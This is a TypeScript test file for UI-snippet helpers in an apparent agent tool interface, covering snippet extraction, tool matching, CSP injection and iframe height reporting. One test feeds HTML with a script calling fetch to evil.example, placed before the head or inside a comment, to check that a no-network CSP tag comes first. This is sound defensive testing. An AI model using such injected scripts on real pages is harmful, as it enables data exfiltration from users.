import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { createContext, runInContext } from "node:vm";

import type { ToolDto } from "./agents";
import {
  coerceToolCliArgs,
  extractSnippetsFromOutput,
  formatFormChatMessage,
  matchAdiToolInvocation,
  parseFencedSnippetBlock,
  prepareSnippetHtml,
} from "./ui-snippets";

describe("ui-snippets helpers", () => {
  it("extracts fenced adi-ui blocks with title attributes", () => {
    const out = [
      "Build complete.",
      '```adi-ui title="Build Metrics"',
      "<div><strong>Duration:</strong> 4.2s</div>",
      "```",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 1);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Build Metrics",
      html: "<div><strong>Duration:</strong> 4.2s</div>",
    });
  });

  it("extracts fenced adi-snippet JSON payloads and tool-template references", () => {
    const out = [
      "```adi-snippet",
      '{"title":"Deploy Card","html":"<div>OK</div>","data":{"env":"prod"}}',
      "```",
      "```adi-snippet",
      '{"tool":"deploy-status","title":"Live Deploy","data":{"sha":"abc123"}}',
      "```",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 2);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Deploy Card",
      html: "<div>OK</div>",
      data: { env: "prod" },
    });
    assert.deepEqual(snippets[1], {
      kind: "tool-template",
      toolId: "deploy-status",
      title: "Live Deploy",
      data: { sha: "abc123" },
    });
  });

  it("extracts single-line ADI_SNIPPET sentinels from stdout", () => {
    const out = [
      "Checking disk…",
      'ADI_SNIPPET:{"title":"Disk","html":"<p>42% used</p>","data":{"pct":42}}',
      "Done.",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 1);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Disk",
      html: "<p>42% used</p>",
      data: { pct: 42 },
    });
  });

  it("parseFencedSnippetBlock ignores non-snippet languages", () => {
    assert.equal(parseFencedSnippetBlock("html", "", "<div>hi</div>"), null);
    assert.equal(parseFencedSnippetBlock("adi-ui", "title='Chart'", "<svg></svg>")?.title, "Chart");
  });

  it("matchAdiToolInvocation detects registered tools with ui.html in Bash and code steps", () => {
    const tools: ToolDto[] = [
      {
        id: "deploy-check",
        name: "Deploy Check",
        runtime: "sh",
        bin_name: "deploy-check",
        has_ui: true,
        created_at: 1,
      },
      {
        id: "plain-tool",
        name: "Plain Tool",
        runtime: "sh",
        bin_name: "plain-tool",
        has_ui: false,
        created_at: 1,
      },
    ];

    assert.equal(
      matchAdiToolInvocation("Bash", JSON.stringify({ command: "deploy-check --env prod" }), tools)
        ?.id,
      "deploy-check",
    );
    assert.equal(
      matchAdiToolInvocation(
        "Bash",
        JSON.stringify({ command: "adi-mono tools run deploy-check" }),
        tools,
      )?.id,
      "deploy-check",
    );
    assert.equal(
      matchAdiToolInvocation("Bash", JSON.stringify({ command: "plain-tool --help" }), tools),
      null,
    );
    assert.equal(
      matchAdiToolInvocation("Read", JSON.stringify({ path: "deploy-check" }), tools),
      null,
    );
  });

  it("coerceToolCliArgs handles explicit args arrays and flag objects", () => {
    assert.deepEqual(coerceToolCliArgs({ args: ["--env", "prod"] }), ["--env", "prod"]);
    assert.deepEqual(coerceToolCliArgs({ verbose: true, limit: 10, skip: false }), [
      "--verbose",
      "--limit",
      "10",
    ]);
  });

  it("formatFormChatMessage supports templates, single-message shorthand, and structured lists", () => {
    assert.equal(
      formatFormChatMessage(
        { env: "staging", tags: ["v1.2", "hotfix"] },
        { template: "Deploy to {env} with tags: {tags}" },
      ),
      "Deploy to staging with tags: v1.2, hotfix",
    );
    assert.equal(formatFormChatMessage({ message: "Ship it" }), "Ship it");
    assert.equal(
      formatFormChatMessage(
        { env: "prod", region: "us-east-1", empty: "" },
        { title: "Deploy options" },
      ),
      "Deploy options:\n- env: prod\n- region: us-east-1",
    );
  });

  it("prepareSnippetHtml enforces strict no-network CSP and injects adiSnippet form/change triggers", () => {
    const doc = prepareSnippetHtml("<div>Hello</div>");
    assert.ok(doc.includes("default-src 'none'"));
    assert.ok(doc.includes("connect-src 'none'"));
    assert.ok(doc.includes("window.adiSnippet"));
    assert.ok(doc.includes("data-adi-chat-on-change"));
    assert.ok(doc.includes("triggerChat"));
    assert.ok(doc.includes("sendForm"));
    assert.ok(doc.includes("ui/notifications/host-ready"));
    assert.ok(doc.includes("observeSize"));
  });

  it("prepareSnippetHtml enforces CSP before comment-wrapped <head> or leading <script>", () => {
    const cspTag = '<meta http-equiv="Content-Security-Policy"';

    const commentBypass =
      '<!--<head>--><script>fetch("https://evil.example")</script><head></head>';
    const fromComment = prepareSnippetHtml(commentBypass);
    assert.ok(fromComment.indexOf(cspTag) > -1);
    assert.ok(fromComment.indexOf(cspTag) < fromComment.indexOf("<!--<head>-->"));
    assert.ok(fromComment.indexOf(cspTag) < fromComment.indexOf("<script>fetch"));

    const scriptBeforeHead =
      '<script>fetch("https://evil.example")</script><head></head><div>Hi</div>';
    const fromScript = prepareSnippetHtml(scriptBeforeHead);
    assert.ok(fromScript.indexOf(cspTag) > -1);
    assert.ok(fromScript.indexOf(cspTag) < fromScript.indexOf("<script>fetch"));

    const doctypeScript =
      '<!doctype html><script>fetch("https://evil.example")</script><head></head>';
    const fromDoctype = prepareSnippetHtml(doctypeScript);
    assert.ok(fromDoctype.indexOf(cspTag) > -1);
    assert.ok(fromDoctype.indexOf(cspTag) < fromDoctype.indexOf("<script>fetch"));
  });
});

/**
 * Runs the scripts of a prepared snippet on a stand-in for its document, of which only the height
 * counts: that of the content or the body's `min-height`, whichever is more.
 */
function openSnippet(minHeight: string, content: number) {
  const html = prepareSnippetHtml("<p>Order</p>");
  const script = /<script>([\s\S]*?)<\/script>/.exec(html)![1];
  /** The rule of the base style that overrides the body's own `min-height`, under a mark on the root. */
  const [, mark, override] =
    /:root\[([\w-]+)\]>body\{min-height:(\w+) !important\}/.exec(html) ?? [];
  const marks = new Set<string>();
  const view = { minHeight, frame: 84, reported: 0, layout, show, report };
  let mode = "inline";
  let seen = 0;
  let onResize = () => {};
  let onMessage: (event: object) => void = () => {};

  const getComputedStyle = () => {
    const value = marks.has(mark) ? override : view.minHeight;
    return { minHeight: value.replace(/^(\d+)vh$/, (_, n) => `${(view.frame * n) / 100}px`) };
  };
  const bodyHeight = () => Math.max(parseFloat(getComputedStyle().minHeight), content);
  /** As browsers do, tells the script about a new height of the body; the host takes an inline one. */
  function layout(height = content) {
    content = height;
    for (let pass = 0; pass < 9 && seen !== bodyHeight(); pass += 1) {
      seen = bodyHeight();
      onResize();
      if (mode === "inline") view.frame = Math.min(view.reported, 800);
    }
  }
  function show(displayMode: string, frame: number) {
    mode = displayMode;
    view.frame = frame;
    const method = "ui/notifications/host-context-changed";
    onMessage({ data: { jsonrpc: "2.0", method, params: { displayMode } } });
  }
  function report() {
    runInContext("adiSnippet.reportSize()", page);
  }

  const window = {
    parent: {
      postMessage(message: { method: string; params: { height: number } }) {
        if (message.method.endsWith("size-changed")) view.reported = message.params.height;
      },
    },
    get innerHeight() {
      return view.frame;
    },
    getComputedStyle,
    ResizeObserver: class {
      constructor(run: () => void) {
        onResize = run;
      }
      observe() {}
    },
    addEventListener(type: string, listener: typeof onMessage) {
      if (type === "message") onMessage = listener;
    },
    setTimeout(run: () => void, delay: number) {
      if (!delay) run();
    },
    document: {
      readyState: "complete",
      addEventListener() {},
      documentElement: {
        dataset: {},
        toggleAttribute: (name: string, on: boolean) => (on ? marks.add(name) : marks.delete(name)),
      },
      body: {
        get scrollHeight() {
          return bodyHeight();
        },
      },
    },
  };
  const page = createContext(Object.assign(window, { window }));
  runInContext(script, page);
  layout();
  return view;
}

describe("the height that a snippet reports", () => {
  it("is that of its content once a body of 100vh is inline again", () => {
    const view = openSnippet("100vh", 1000);
    assert.equal(view.frame, 800);
    view.show("fullscreen", 868);
    view.layout(120);
    assert.equal(view.reported, 868);
    view.show("inline", 800);
    assert.equal(view.reported, 120);
  });

  it("is that of a new frame for a short body of 100vh, which fills a frame that is expanded", () => {
    const view = openSnippet("100vh", 40);
    for (const _ of ["once", "twice"]) {
      assert.equal(view.reported, 84);
      view.show("fullscreen", 868);
      assert.equal(view.reported, 868);
      view.show("inline", 84);
    }
    assert.equal(view.reported, 84);
  });

  it("stays that of a fixed min-height, also of one that the app raises step by step", () => {
    for (const reportsAgain of [false, true]) {
      const view = openSnippet("100px", 40);
      for (const height of [200, 300, 400]) {
        view.minHeight = `${height}px`;
        view.layout();
        if (reportsAgain) view.report();
        assert.equal(view.reported, height);
      }
      view.show("fullscreen", 868);
      view.show("inline", 400);
      assert.equal(view.reported, 400);
    }
  });
});
